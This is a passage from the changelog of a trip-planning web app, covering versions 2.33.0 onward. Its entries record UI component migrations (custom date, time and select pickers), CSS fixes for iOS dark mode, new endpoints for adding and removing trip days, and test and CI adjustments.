redirect 到 /add-custom-stop fullpage）。本版補完 mobile 路徑 coverage。

新檔 `tests/e2e/add-custom-stop-page.spec.js`：

- **mobile-only: page render + 4 form fields + confirm disabled wedge**
  驗 mobile viewport 進 /add-custom-stop 後 add-custom-stop-page render，
  title/address/time/duration/note 5 個 fields visible，confirm 在 title-only
  無 map coord 時保持 disabled（對齊 AddStopPage v2.31.94 wedge guard）
- **mobile-only: TripTimePicker trigger 顯 --:-- placeholder**
  驗 v2.33.21 TripTimePicker migration 仍 render 在 mobile fullpage
- **desktop redirect 反向驗證**
  Desktop project 進 /add-custom-stop 應被 MobileOnlyRoute redirect 到 /trips

每個 test 用 `testInfo.skip(...)` 明確區分 mobile-only / desktop-only。

## [2.33.25] - 2026-05-23

**Fix: master CI mobile e2e flaky — skip 4 desktop-only AddStopPage tests on mobile**

master CI 連續 5 個 fail 全在 mobile-chrome / mobile-safari project。Root cause：
`AddStopPage.tsx:776-787` 設計 — mobile (≤1023px) 切自訂 tab 自動 redirect 到
`/add-custom-stop` (fullpage, IME-safe)，testid 改 `add-custom-stop-*` 不再是
`add-stop-custom-*`。

`add-stop-page.spec.js` (3 個) + `qa-flows.spec.js` (1 個) 直接 assert
`add-stop-custom-*` testid → mobile redirect 後 element 找不到 → 失敗。

PR CI 因為只跑 chromium (`.github/workflows/ci.yml` matrix gated on `pull_request`)
所以這些 mobile fail 只在 master push 才暴露。

Fix：4 個 affected tests 加 `testInfo.skip(testInfo.project.name.startsWith('mobile-'))`
明確標示「desktop-only inline tab」。mobile 路徑 (/add-custom-stop) 由 e2e
`add-custom-stop-*.spec.js` 覆蓋（未來 follow-up）。

## [2.33.24] - 2026-05-22

**Fix: AddStopPage 自訂 tab 開始時間 input migrated to TripTimePicker**

v2.33.21 inventory `type="time"` grep 漏抓 `AddStopPage.tsx:1331` — 該
input 用 `type="text"` 接受 free-form 文字（placeholder 顯示「Day 01 ·
17:00」hint）。Prod QA 驗證 v2.33.23 scroll-center fix 時，把 AddStopPage
自訂 tab 開啟發現它仍 native input。

Fix: 同 5 個 native time 改 TripTimePicker — wrapper div 帶 testid，picker
trigger 自帶 22px bold center + chevron。Placeholder 統一成預設「--:--」。

無 prod 行為改動（state 仍 `customTime: string`，submit 仍經 join HH:MM
join）。

## [2.33.23] - 2026-05-22

**Fix: TripTimePicker popover 開啟時不 scroll center 到 selected value**

Prod QA 發現 EditEntryPage 開「抵達 22:07」picker 時，popover 顯示 00-04
+ 00-20（沒 scroll 到 22 + 05）。

Root cause 2 個：
1. `requestAnimationFrame` 內 query 元素時，PopoverPanel portal 雖 mount
   但 layout/scroll 尚未 ready → scrollIntoView 無效
2. 既有 value 的 minute 若非 `minuteStep` 整數倍（22:07，step=5），minute
   column 內無對應 cell → 完全無 scroll target

Fix:
- `setTimeout(60ms)` 取代 `requestAnimationFrame`（等 transition + layout）
- `scrollTop = offsetTop - half-height` 直接設 parent scroll，避免
  `scrollIntoView` 把整頁也 scroll
- 既有 mm 非 step 整數倍 → reduce 找最近 step cell（07 → 05）

## [2.33.22] - 2026-05-22

**Chore: page-scoped input/select CSS cleanup (v2.33.16/17/19/21 follow-up)**

v2.33.16-21 把所有 native `<select>` / `<input type="date">` / `<input
type="time">` 換成 Trip* components 後，多支 page 的 page-scoped CSS rules
已成 dead code（無 callsite）。本次 sweep 移除：

- `src/pages/AddPoiFavoriteToTripPage.tsx`：`.tp-favorites-add-to-trip
  .tp-form-select`/`.tp-form-input` 整批規則（含 dark mode + mobile font-size）
- `src/pages/AddEntryPage.tsx`：`.tp-add-entry-daypicker-select`（含
  chevron data:image + focus ring）
- `src/pages/EditTripPage.tsx`：`.tp-shift-modal-input`（含 webkit-date-time-value
  + focus ring）

順手收：
- `src/pages/AddCustomStopPage.tsx`：title input className `.tp-custom-stop-input`
  → `.tp-input-long`（page-scoped rule 同步移除）
- `src/pages/EditEntryPage.tsx`：抵達/離開卡片 (`.tp-edit-entry-time-card`)
  原 wrapper 自帶 border + padding，TripTimePicker 自己也有 trigger border →
  double frame 視覺 bug。改 wrapper 只保留 label + flex（gap 6px），由
  TripTimePicker 顯示 input frame。

### Tests

tsc clean / vitest 269 files / 2082 tests pass。`edit-entry-time-row-overflow.test.ts`
assert 反轉：原 `.tp-edit-entry-time-card input` 規則消失，overflow guard
改靠 grid minmax(0, 1fr) + card min-width: 0 兩道防線（button trigger
overflow:hidden text-overflow:ellipsis 在 TripTimePicker.styles 自帶）。

## [2.33.21] - 2026-05-22

**Feat: TripTimePicker — 5 個 native `<input type="time">` 改網站風格**

v2.33.17 把 calendar + select 改 headless library + terracotta theme，但
5 個 `type="time"` 仍是 native OS chrome（iOS rotating drum / Chrome native
list）。v2.33.21 補完三件套 — TripTimePicker = `@headlessui/react` Popover +
2-col scrolling lists (hour 0-23 + minute 0-55 by 5)。

### Added

- `src/components/TripTimePicker.tsx` + `TripTimePicker.styles.ts`
  - Trigger: tp-input-short solo 22px bold center, 44px tap target
  - Popover: 2-col scrolling lists, 240px height, scroll-snap-y
  - Hour cell 0-23 (data-h attr), Minute cell by `minuteStep` prop
    (default 5, options 1/5/10/15/30)
  - scrollIntoView center on open，is-selected accent bg
- `tests/unit/__helpers__/tripTimePicker.ts` — `pickTime(testId, 'HH:MM')`

### Migrated 5 callsites

- AddCustomStopPage 開始時間 (`add-custom-stop-time`)
- AddPoiFavoriteToTripPage 開始/結束時間 (`favorites-add-to-trip-start/end`)
- EditEntryPage 抵達/離開 (`edit-entry-start-time/end-time`) +
  順手把 `<label>` wrapper 改 `<div>` 因為 picker 自帶 button trigger

### Test refactors (fireEvent.change → pickTime helper)

- poi-favorite-add-to-trip-form: 5 callsites updated
- poi-favorite-add-to-trip-states: 2 callsites updated
- edit-entry-page: 3 callsites updated（含 value 讀取 → button textContent）

### Tests

tsc clean / vitest 269 files / 2082 tests pass / 新 TripTimePicker 8 tests.

## [2.33.20] - 2026-05-22

**Fix: companion-resolver.test.ts beforeAll hookTimeout — CI flaky 修復**

`tests/unit/companion-resolver.test.ts` 在 master CI 多次 fail：
`Hook timed out in 10000ms` 於 `beforeAll`。Local 跑通常 5-6s 但 CI
runner cold-start miniflare D1 偶爾 >10s 觸發 vitest default hookTimeout。
Fix：`beforeAll(..., 30_000)` 明確 30s budget。

加入 v2.33.19 prod QA 完整 v2.33.19 verify 截圖：
- `qa-2-v2.33.19-newtrip-end-date.png`
- `qa-4a-v2.33.19-favorites-trip.png`
- `qa-4b-v2.33.19-favorites-day.png`

對齊 qa-5/6/7 的 v2.33.19 再 screenshot — 5 個 TripSelect 全驗 dual chevron 拔掉。

## [2.33.19] - 2026-05-22

**Fix: dual chevron on TripSelect — `.tp-select` class name collision**

Prod QA 截圖發現 v2.33.17 ship 完 TripSelect 渲染出兩個 chevron：

1. trigger button 內 `.tp-select-chev` SVG（正確 — 開啟時 rotate 180）
2. 同一 row 右側 12px 額外 down-chevron（多餘）

Root cause: v2.31.81 在 `css/tokens.css` 加 native `<select>` chrome
override，selectors 含 `.tp-form-row > select` 與 `.tp-select` 兩條，包
含 `appearance: none` + `background-image: data:image/svg... chevron`
+ `padding-right: 36px` + `min-height: 40px`。v2.33.17 TripSelect
wrapper `<div>` 用了同名 class `.tp-select`，wrapper div 被 legacy CSS
誤套用 chevron background → user 看到第二個 chevron。

Fix: 刪掉 `css/tokens.css` 內 `.tp-form-row > select` + `.tp-select`
規則（v2.33.17 migrated 6 個 callsites 已不用 native `<select>`；4 個
auth pages 驗過 `<input>` only 無 `<select>`）。共 3 個 block 移除：

- `.tp-form-row > input, ... > select, .tp-select { padding... }` —
  從中移除 `> select, .tp-select`
- `.tp-form-row > select, .tp-select { appearance: none; ... }` — 整 block 移除
- `body.dark .tp-form-row > select, body.dark .tp-select { ... }` — 整 block 移除
- `.tp-form-row > input:focus, ... > select:focus, .tp-select:focus` —
  從中移除 `> select:focus, .tp-select:focus`

tsc clean / TripSelect 6 tests pass / v2.31.81 13 tests pass。

## [2.33.18] - 2026-05-22

**Fix: E2E qa-flows.spec.js 用 TripDatePicker helper 取代 native fill('YYYY-MM-DD')**

v2.33.17 把 NewTripPage 的 `<input type="date">` 換成 TripDatePicker（button-based）
之後，e2e Flow 1「新增行程」test 跑 `page.getByTestId('new-trip-start-input').fill(iso)`
失敗 — Element is not an `<input>`。新 helper `tests/e2e/_helpers/pickDate.js`：

- 點 trigger 開 popover
- 比對 `.rdp-month_caption` 中文 caption「2026 年 8 月」+ navigate prev/next 到 target month
- 點 `.rdp-day:not(.rdp-outside)` day cell（避開 muted prev/next-month days）
- 等 popover 關閉再 return

無 prod 行為改動。

## [2.33.17] - 2026-05-22

**Feat: 日曆 + Select 改網站風格（取代 native popup）。** User sign-off
mockup `docs/design-sessions/2026-05-22-calendar-select-mockup/` Variant B
Spacious（44px cell / 20px padding / iOS HIG tap target）。

### Why

v2.33.16 把 input trigger 樣式統一到 `tp-input-short`，但 native
`type="date"` 跟 `<select>` 的彈出層仍是 OS chrome（iOS rotating drum /
macOS native calendar / Chrome native list），跨平台不一致也不符合
Terracotta 視覺。改用 headless library + 自訂 popover 才能根本解決。

### Added

- `react-day-picker@9` + `date-fns@4` + `@headlessui/react@2` deps
- `src/components/TripDatePicker.tsx` + `TripDatePicker.styles.ts`
  - Wrap `DayPicker`，trigger 重用 tp-input-short solo 樣式
  - 44px cell, 18px nav button, terracotta accent/today/selected
  - ISO string ("YYYY-MM-DD") 進出，與既有 callsites drop-in 相容
  - 中文星期 / 月份 formatter（日一二三四五六 / 2026 年 5 月）
  - Outside-click 關 + Esc 關 + a11y aria-haspopup="dialog"
- `src/components/TripSelect.tsx` + `TripSelect.styles.ts`
  - Wrap headless-ui `Listbox`，44px row, accent-subtle hover
  - `variant: 'default' | 'pill'`：pill (32px / footnote / radius-full)
    給 TripsListPage 排序 toolbar；default 給 form field
  - Generic `<V extends string | number>` 保留 type safety
- `tests/unit/__helpers__/tripSelect.ts` — pickFromTripSelect helper
  替代 native fireEvent.change pattern
- `tests/unit/trip-date-picker.test.tsx` (6 test)
- `tests/unit/trip-select.test.tsx` (6 test)
- `tests/setup-jest-dom.js` 加 ResizeObserver stub（@headlessui 需要）

### Migrated 3 date callsites → TripDatePicker

- NewTripPage 出發 / 回程
- EditTripPage shift modal「變更出發日期」

### Migrated 6 select callsites → TripSelect

- AddPoiFavoriteToTripPage 行程 + 天數
- EditTripPage 顯示語言
- EntryActionPage copy/move 時段
- TripsListPage 排序（variant="pill"）
- AddEntryPage Day dropdown

### Test refactors（fireEvent.change → click trigger + click option）

- poi-favorite-add-to-trip-form.test.tsx × 4 callsites
- poi-favorite-add-to-trip-states.test.tsx × 3 callsites
- add-entry-page.test.ts — option-testid assertion 改 TripSelect import
- v2_31_81-batch-ux-fixes.test.ts §3 重寫：5 callsites import TripSelect

### Tests

tsc clean / vitest 268 files / 2074 tests pass。

## [2.33.16] - 2026-05-22

**Refactor: Input 二系統 — `.tp-input-long` (一般文字) + `.tp-input-short`
(固定格式短值 22px bold)。** User sign-off mockup
`docs/design-sessions/2026-05-21-input-full-inventory/two-styles-proposal.html`。

### Design

74 個 input 用 4 種 styles 收斂成 2 種正式 system class：

- **`.tp-input-long`** — email / password / 標題 / 地址 / 描述 / 備註 /
  搜尋 / textarea / 長 select。Padding 12 14 / border 1.5px / radius lg /
  bg secondary / font body / left align。
- **`.tp-input-short`** — time / date / 短 number / 短 select。提供兩種
  pattern：(a) wrapper + label + input nested、(b) solo 直接套 input
  (透過 `input.tp-input-short` 高 specificity override)，避免 JSX 重構。

### Added

`css/tokens.css @layer base`：
- 完整 `.tp-input-long` rule (含 textarea 加長 + select chevron 變化)
- 完整 `.tp-input-short` wrapper pattern + solo input pattern
- 兩者都 inherit v2.33.11 + v2.33.12 base 的 `color-scheme: light` /
  `appearance: none` / accent focus ring

### Migrated 7 callsites to `.tp-input-short` (solo)

- NewTripPage 出發 / 回程 date
- EditTripPage shift modal date (替換 `.tp-shift-modal-input`)
- AddPoiFavoriteToTripPage 開始 / 結束時間 (替換 `.tp-form-input.tabular`)
- AddCustomStopPage 開始時間 + 停留分鐘 (替換 `.tp-custom-stop-input`)
- AddStopPage 預估停留 number
- TravelPillDialog transit min
- EditEntryPage transit min

EditEntryPage 抵達 / 離開 (`.tp-edit-entry-time-card` wrapper pattern)
保留 — 已在 card pattern，rename 屬未來 cleanup。

### Long callsites 不顯式遷移

無 className 的 text/email/textarea/select 由 v2.33.12 `:where()` base
layer 處理（Terracotta tokens 同 `.tp-input-long`，視覺等效）。後續若要
拔除 `.tp-form-input` / `.tp-new-form-row input` / `.tp-edit-row input`
等 page-scoped class 再做 sweep。

### Tests

tsc clean / vitest 266 files / 2061 tests pass。

## [2.33.15] - 2026-05-21

**Fix: shift modal「取消」button fallback browser native 黑底白字。** User
prod 截圖回報「按鈕和 mockup 不同」— 取消看起來是 dark/black solid，
不是 mockup 期待的 light outlined。

### Root cause

v2.33.8 起 shift modal cancel button 用 `.tp-confirm-btn` + `.tp-confirm-btn-cancel`
className。這兩個 class 定義在 `ConfirmModal.tsx` 的 SCOPED_STYLES 內部
— 只有 ConfirmModal mount 才注入到 DOM。Shift modal 單獨開時，
`.tp-confirm-btn*` 樣式沒注入 → 取消 button fallback 到 browser native button
default（dark/black bg + white text on Safari/Chrome）。

同 v2.33.9 `.tp-confirm-backdrop` 同類 bug。

### Fix

`src/pages/EditTripPage.tsx`：
- JSX：`tp-confirm-btn tp-confirm-btn-cancel` → `tp-shift-modal-btn tp-shift-modal-cancel`
- 同步：`tp-confirm-btn tp-shift-modal-confirm` → `tp-shift-modal-btn tp-shift-modal-confirm`
- Container：`tp-confirm-actions` → `tp-shift-modal-actions`
- SCOPED_STYLES 加完整定義（cancel: secondary bg / foreground text / border;
  confirm 保留 accent solid）

避免再依賴別 component 的 scoped CSS。

## [2.33.14] - 2026-05-21

**Fix: day-remove ✕ button 改用 accent-deep (terracotta) 不用 destructive
red。** User 回報「不要紅色，要和手機一樣」 — v2.33.13 加的 destructive-bg
tint 反而讓桌機更紅，user 視覺對齊期待是 Tripline 暖橘色系。

### Root cause

`--color-destructive: #C13515` (warm-red vermilion) 在 mobile retina 高密度
螢幕渲染偏 terracotta，desktop 大畫面看起來偏 vivid red。v2.33.13 又加
`--color-destructive-bg` (#FDECEC) 淡紅 tint 加重紅感。

### Fix

`src/pages/EditTripPage.tsx` `.tp-edit-day-remove`：

- Default hover: `var(--color-destructive)` → `var(--color-accent)` + accent-subtle bg + accent-deep text
- `.has-entries-warning`: `var(--color-destructive)` → `var(--color-accent-deep)`
  - border-color + color 都改 accent-deep (#B85C2E)
  - 移除 v2.33.13 加的 destructive-bg tint
- `.has-entries-warning:hover`: solid destructive → solid accent-deep + white text

Real destructive moment (confirm dialog) 仍保留紅色（ConfirmModal 內部 token）。

### Rationale

Accent-deep 是 Tripline 既有設計系統暖橘色，跨 device 渲染一致。warning
state 提示力道仍夠（border + icon 都變色），但不會造成 mobile/desktop
色差感。

## [2.33.13] - 2026-05-21

**Polish: shift 功能 copy 改「變更出發日期」+ ✕ button 視覺對齊手機紅度。**
User prod 回報「版面不正確 working 改為變更出發日期」+「紅框刪除按鈕顏色
與手機不同 請對齊手機色碼」。

### Copy 改動 (`src/pages/EditTripPage.tsx`)

- Section button: 「Day 1 起始日期：5/1（五）」→「出發日期：5/1（五）」
- Modal title: 「整體平移行程」→「變更出發日期」
- Modal label: 「Day 1 起始日期」→「出發日期」
- Confirm button: 「確認平移 / 平移中⋯」→「確認變更 / 變更中⋯」
- Toast: 「已平移到 8/15」→「出發日期已變更為 8/15」

### ✕ button 視覺對齊

`.tp-edit-day-remove.has-entries-warning` 加 `background:
var(--color-destructive-bg)` (淡紅 tint #FDECEC)。原本只有 red border +
red icon，background 還是 cream，desktop 大畫面下 anti-aliasing 讓 ✕ icon
看起來偏淡。加 bg tint 後三層 (border + bg + icon) 都帶紅，視覺更貼近
mobile retina 渲染。Hover 仍走 destructive solid 不變。

### Tests

`edit-trip-day1-start-date-shift.test.ts` 更新驗新 copy + 確認舊 copy
不再 render（21 tests）。

## [2.33.12] - 2026-05-21

**Fix: 全域 input / textarea / select baseline — 確保任何新加 input 自動套
Terracotta 樣式。** User 要求「Input 也用全域控制 避免遺漏」(v2.33.11 只
管 date/time)。

### Context

v2.33.11 加了 native date/time input 全域 color-scheme: light 保護。但
text/email/password/search/number/textarea/select 等仍散落各 page 自己
scope CSS（`.tp-form-input` / `.tp-new-form-row input` / `.tp-edit-row
input[type=text]` 等）。新增頁面忘加 page-scoped class → fallback 到
browser native default（白底藍 focus ring），不符 Tripline 風格。

### Fix

`css/tokens.css @layer base` 加全域 baseline rule，用 `:where()` 把
specificity 降為 0 讓 page-scoped class 易 override：

```css
:where(
  input:not([type=checkbox|radio|file|range|color|button|submit|reset|hidden|image]),
  textarea, select
) {
  padding: 12px 14px;
  border: 1.5px solid var(--color-border);
  border-radius: var(--radius-lg);
  background-color: var(--color-secondary);
  color: var(--color-foreground);
  font: inherit;
  font-size: var(--font-size-body);
  min-height: var(--spacing-tap-min);
  outline: none;
  transition: border-color 120ms, box-shadow 120ms, background-color 120ms;
}
:where(...):focus {
  border-color: var(--color-accent);
  background-color: var(--color-background);
  box-shadow: 0 0 0 3px var(--color-accent-subtle);
}
:where(input[type=checkbox], input[type=radio]) {
  accent-color: var(--color-accent);
  cursor: pointer;
}
```

### 涵蓋

- 28+ text-type inputs (text/email/password/search/tel/url/number)
- 14+ textarea
- N selects
- All checkbox/radio (accent-color)

排除 checkbox/radio/file/range/color/button/submit/reset/hidden/image 從
text-input baseline（這些有自己視覺語意）。

### 不會 regression

`:where()` specificity 0 → 既有 page-scoped class（`.tp-form-input`、
`.tp-edit-row input[type=text]` 等）100% 仍 override 成功。

## [2.33.11] - 2026-05-21

**Fix: 全域 native date/time input 在 iOS Safari dark mode 防護。** v2.33.10
只修了 EditTripPage shift modal 一個 input。User 要求 audit 所有 input 並
統一修。

### Audit (docs/design-sessions/2026-05-21-input-styles-audit/audit.html)

7 個 native `<input type="date"|"time">` callsites 全部缺 `color-scheme:
light` 保護：
- NewTripPage.tsx:818, 829 — 出發 / 回程 date
- AddPoiFavoriteToTripPage.tsx:557, 570 — 開始 / 結束時間
- AddCustomStopPage.tsx:565 — 開始時間
- EditEntryPage.tsx:1347, 1360 — 抵達 / 離開時間

加上 EditTripPage shift modal date 共 8 處（後者 v2.33.10 已局部修）。

### Fix

`css/tokens.css` `@layer base` 加全域 rule，自動套到所有 `input[type=
"date"|"time"|"datetime-local"|"month"|"week"]`：

```css
color-scheme: light;
-webkit-appearance: none;
appearance: none;
background-color: var(--color-background);
color: var(--color-foreground);
font-variant-numeric: tabular-nums;

::-webkit-date-and-time-value {
  color: var(--color-foreground);
  text-align: inherit;
}
::-webkit-calendar-picker-indicator {
  opacity: 0.6;
  cursor: pointer;
}
```

### 未來保證

新增 native date/time input 自動 inherit 此防護，不會再發生 iOS dark mode
黑底黑字事件。Page-scoped CSS 仍可 override `background-color` 對齊各 page
palette。

## [2.33.10] - 2026-05-21

**Fix: shift modal date input 在 iOS Safari 系統深色模式下背景變黑，文字幾乎
看不見。** User 真機截圖回報。

### Root cause

`<input type="date">` 在 iOS Safari 沒設 explicit `background` / `color` /
`color-scheme` 時，會跟系統 dark mode 走 → 整個 input 變黑背景黑字。
桌機 Chrome 沒問題（系統不在 dark mode）但 iOS Safari 立刻翻車。

### Fix

`src/pages/EditTripPage.tsx` `.tp-shift-modal-input`：
- `background: var(--color-background)`
- `color: var(--color-foreground)`
- `color-scheme: light` — 明確告訴 iOS 不要跟系統 dark mode
- `-webkit-appearance: none` + `appearance: none` — 移除 iOS native dark style
- `::-webkit-date-and-time-value` 加 color override 保 value 文字色

### Tests

既有 5 個 source-grep test 仍 pass（CSS-only fix，testid + selector 不變）。

## [2.33.9] - 2026-05-20

**Fix: 整體平移行程 modal backdrop CSS 沒套用 → modal 跌到 viewport 外。**
v2.33.8 prod QA 立刻發現。

### Root cause

v2.33.8 reuse `.tp-confirm-backdrop` className，但該 class 定義在
`src/components/shared/ConfirmModal.tsx` 的 SCOPED_STYLES — 只在 ConfirmModal
mount 時 inject 到 DOM。Shift modal 單獨開（無 ConfirmModal）時，
`.tp-confirm-backdrop` 樣式沒注入 → backdrop 變 `position: static`、
`display: block` → modal 子元素跌到 viewport 下面 (y=844px out of view)。

### Fix

`src/pages/EditTripPage.tsx` SCOPED_STYLES 加自己的 `.tp-shift-backdrop`
class (與 `.tp-confirm-backdrop` 同 spec：`position: fixed; inset: 0;
z-index: 1100; display: grid; place-items: center`)。Modal markup 改 className 對應。

### Tests

既有 5 個 frontend source-grep test 都仍 pass（不需新測試，純 CSS class
rename）。

## [2.33.8] - 2026-05-20

**Feat: EditTripPage 加「整體平移行程」入口，直接設定 Day 1 起始日期讓全
trip 平移。** User 需求：「修改天數提供另外一種模式 直接設定 Day 1 的
起始日期」。

### Design

Mockup `docs/design-sessions/2026-05-20-day1-start-date-shift/` V2 button +
modal 中選，user 指定：文字精簡 + 不需 icon。

### Added

**Backend** `POST /api/trips/:id/days/shift` body `{ startDate: 'YYYY-MM-DD' }`：
- 計算 delta = startDate - day_num=1 之 date
- Batch UPDATE 所有 trip_days 的 date + day_of_week (delta-based shift)
- Gap-preserving：原 dates 之間的 gap 自動 preserve
- 空 trip / 有 null date 拒 (400)
- Returns `{ ok, newStartDate, newEndDate, daysShifted }`

**Frontend** EditTripPage:
- 「Day 1 起始日期：5/1（五）」精簡單行 button（chev right，無 icon），
  放在 section helper text 下方、prepend「+ 加一天」card 上方
- 點 button → modal（title「整體平移行程」+ date input + preview
  「5/1（五）– 5/5（二）→ 8/15（六）– 8/19（三）」+ 取消/確認）
- 確認後 POST `/days/shift` + refetch + toast「已平移到 8/15」
- Confirm button disabled when new date 等於原 Day 1 date (no-op guard)

### Tests

- API: `tests/api/trips-days-shift.integration.test.ts` 6 tests (含
  gap-preservation、no-op delta=0、validation、auth)
- Frontend: `tests/unit/edit-trip-day1-start-date-shift.test.ts` 5
  source-grep tests

## [2.33.7] - 2026-05-20

**Feat: EditTripPage 中間天 gap 加 dashed placeholder「+ 加回 M/D」可點擊還原。**
User 要求：「移除中間天後留下虛線框，然後可以加回」。

### Context

v2.33.1 fix DELETE 保留 dates → 中間天移除後 date 序列出現 gap (e.g. 5/1, 5/2, 5/4, 5/5)。
之前 UI 沒視覺呈現這個 gap → user 不知道有缺日 / 無法加回。

### Added

**Backend**: `POST /api/trips/:id/days` 新 `position: 'insert'` + `date` body：
- 找 < insertDate 的 days 數量 → newDayNum = count + 1
- 後續 days (≥ newDayNum) 逆序 day_num += 1（避開 D1 UNIQUE constraint）
- 拒重複日期（400 if date 已存在）

**Frontend** EditTripPage：
- 新 helpers: `daysBetween(d1, d2)` / `shiftDateByDays(date, n)` / `chineseDayOfWeek(date)`
- `handleRestoreDay(date)` callback → POST insert + refetch + toast
- 渲染 day list 用 `flatMap` 偵測連續兩天 date 是否 contiguous，gap 處 render
  `<button class="tp-edit-day-gap">` dashed 邊框、accent-tertiary 底色、
  「+ 加回 5/3（六）」label
- Hover state 變成 accent dashed + colored plus icon
- testid `edit-trip-day-gap-${gapDate}`

### Tests

- API: `trips-days-mutate.integration.test.ts` 加 3 個 insert tests (13 total)
- Frontend: `edit-trip-days-management.test.ts` 加 gap detection + render + CSS test (16 total)

## [2.33.6] - 2026-05-20

**Feat: TripPage 右上「⋯」action menu 加「編輯行程」入口。** User 要求：
詳細頁可從 menu 直接編輯，不用退回 trips list 用 card menu。

### Added

`TripsListPage.tsx::EmbeddedActionMenu`:
- `onEdit` prop (() => void)
- 新 menu item「編輯行程」放最前面（Icon edit + label），對齊
  TripCardMenu 順序：編輯行程 → 共編設定 → AI 健檢 → 列印 → 下載格式
- testid `trip-embedded-menu-edit-${tripId}`
- Caller (line 1247) wire `onEdit={() => navigate('/trip/:id/edit')}`

### Tests

`tests/unit/trip-detail-action-menu-edit.test.ts` 5 個 source-grep。

## [2.33.5] - 2026-05-20

**Fix: EditTripPage day-remove ✕ icon 沒 render — wrong Icon name。** User
prod 截圖回報「紅框 ✕ 不見了」— remove button 顯示空圓圈。

### Root cause

`EditTripPage.tsx:970` 用 `<Icon name="x" />`，但 Icon component
（`src/components/shared/Icon.tsx`）只有 `x-mark` / `x-circle`，沒有 `x`
→ `IconMap[name]` undefined → `<svg>` 空白 → 圓圈內無 ✕ 符號。

### Fix

`name="x"` → `name="x-mark"`。

### Tests

`edit-trip-days-management.test.ts` 加 15th test 驗 icon name + 不再用「x」。

## [2.33.4] - 2026-05-20

**Polish: AddCustomStopPage Day context strip 改 M/D 短格式對齊 mockup。**
QA 對比 2026-05-18 add-custom-stop mockup 發現 Day label 用 ISO `2026-07-31（五）`，
mockup 是 `7/28（一）` 短格式（跟 v2.33.2 EditTripPage 同類問題）。

### Fix

`AddCustomStopPage.tsx::deriveDayLabel`：
- import 既有 `formatDateLabel(date)` from `src/lib/mapDay.ts`
- ISO date `2026-07-31` → `7/31`

### Tests

`add-custom-stop-day-label-short-date.test.ts` 3 個 source-grep。

## [2.33.3] - 2026-05-20

**Polish: 行程天數 day row 加總距離「· X km」對齊 mockup。** v2.33.2 仍漏
mockup 「7 個景點 · 33 km」的 km 部分。

### Fix

`EditTripPage.tsx`：
- 新 helper `computeTotalKm(timeline)`：從 `trip_entries[].travel.distanceM`
  sum + rounded km（對齊 DaySection 既有 `getTotalKm` 邏輯）
- `DaySummary` interface 加 `totalKm: number | null`
- Day row conditional render：
  - has entries + has km: `${count} 個景點 · ${totalKm} km`
  - has entries no km: `${count} 個景點`
  - empty: `空`

### Tests

`edit-trip-days-management.test.ts` 14th test 驗 computeTotalKm wire +
conditional render。

## [2.33.2] - 2026-05-20

**Polish: EditTripPage 行程天數 section date 顯示對齊 mockup 用 M/D 短格式。**
v2.33.0 prod QA 對比 mockup 發現視覺差異。

### Root cause

v2.33.0 day row + header + ConfirmModal 都用 raw ISO `2026-05-01（五）`，
mockup 設計用 `5/1（五）` 短格式。長 ISO 在 mobile 390px viewport 占 row
寬太多，跟原 mockup 的「Day 1 · 7/29（三）· 7 個景點 · 33 km」風格不符。

### Fix

新 helper `formatShortDate('2026-05-01')` → `'5/1'`，三處套用：
- Day row date label
- Section header「5/1（五）– 5/5（二），共 5 天」
- ConfirmModal 對話「Day 1（5/1）目前是空的」

### Tests

`edit-trip-days-management.test.ts` 加 13th test 驗 formatShortDate 三處 wire。

## [2.33.1] - 2026-05-20

**Fix: DELETE /api/trips/:id/days/:num 不再 shift dates — 修 prepend +
delete-first 不對稱問題。** v2.33.0 prod QA 立刻發現的 bug。

### Root cause

v2.33.0 backend DELETE 在 cascade subsequent days 時，把 day_num **和**
date 同時 shift up 1 天：
- 用戶 prepend 加 Day 1 = 4/30（trip 4/30-5/5）→ delete Day 1（empty）
  → 預期回到原 5/1-5/5，但實際變 4/30-5/4
- 整個 trip 提前 1 天，違反 prepend / delete-first 對稱性
- 中間刪除 day 也會「整體上移」→ entry 的 calendar date 跟著變

### Fix

`functions/api/trips/[id]/days/[num].ts onRequestDelete`：

- 後續 days **只 renumber day_num**（`day_num -= 1`）
- **dates / day_of_week 保留**不動
- Trade-off: 中間刪 day 會在日期上留 gap（e.g. 5/1, 5/2, 5/4, 5/5）— 但
  Tripline 不強制 contiguous dates，user 意圖「我刪掉那天，其他天不變」
  比 contiguous 重要

### Frontend warning 更新

ConfirmModal warning「後續天數的日期會自動上移」→ 「後續天數的 Day
編號會往前遞補（日期保留，可能會留下空檔的日子）。」

### Tests

更新 `trips-days-mutate.integration.test.ts`：
- 中間天刪除測 dates 保留（剩 4/1, 4/2, 4/4, 4/5）
- 新增「刪除第一天」test 確認 prepend / delete-first 對稱

## [2.33.0] - 2026-05-20

**Feat: EditTripPage 加「行程天數」section — 任意天可增 / 減，移除有
景點的天 → 紅色 destructive confirm + cascade 刪除 entries。** 取代
v2.32.5 之前的 read-only date section。

### Context

Prod QA pain point：建好 trip 後想加 1 天或刪掉空的尾巴 day 必須建新行程。
v2.32.5 之前的「修改日期請另建新行程」placeholder 不再夠用。本 PR 加完
days CRUD + 即時 mutation pattern（atomic 比 queue-and-commit 安全，
cascade 刪 entries 不可復原）。

### Design (mockup sign-off 2026-05-20)

`docs/design-sessions/2026-05-20-edit-trip-days-management/`：
- V1 (per-day list + 雙向 card-style add button) 中選 + user 指定 visual:
  card 同 row 大小 + accent-subtle 底色 + 「+ 加一天」label

### Added

- **Backend new endpoints**：
  - `POST /api/trips/:id/days` body `{ position: 'start' | 'end' }`
    - `end`: day_num = max+1, date = max+1d
    - `start`: 既有 day_num 逆序 +1（D1 row-by-row UNIQUE check 要求逆序）,
      INSERT day_num=1 + date = min-1d
    - Returns `{ day: { id, dayNum, date, dayOfWeek, label, title } }`
  - `DELETE /api/trips/:id/days/:dayNum`
    - Cascade trip_entries via FK (ON DELETE CASCADE)
    - 後續 days：day_num -= 1 + date 上移 1 天 + day_of_week 重算
    - 最後一天禁刪（trip 至少 1 天）
    - Returns `{ ok: true, removedEntryCount }`
- **Frontend EditTripPage** 新「行程天數」section：
  - 日期區間 header 從 days 衍生（取代 read-only date section）
  - Card-style「+ 加一天」 button 雙向（list 上方 prepend / 下方 append）
  - Per-day row 含 ✕ button + entry count（has-entries → 紅色 border）
  - 點 ✕ → ConfirmModal「刪除 Day N？」+ has-entries 加「後續日期上移」warning
  - Toast feedback「Day N 已刪除（連同 X 個景點）」/「已在最前 / 最後加入一天」
- 9 個 backend integration tests `tests/api/trips-days-mutate.integration.test.ts`
- 12 個 frontend source-grep tests `tests/unit/edit-trip-days-management.test.ts`

### Changed

- EditTripPage hint: 「修改行程基本設定 + 目的地。修改日期請另建新行程」
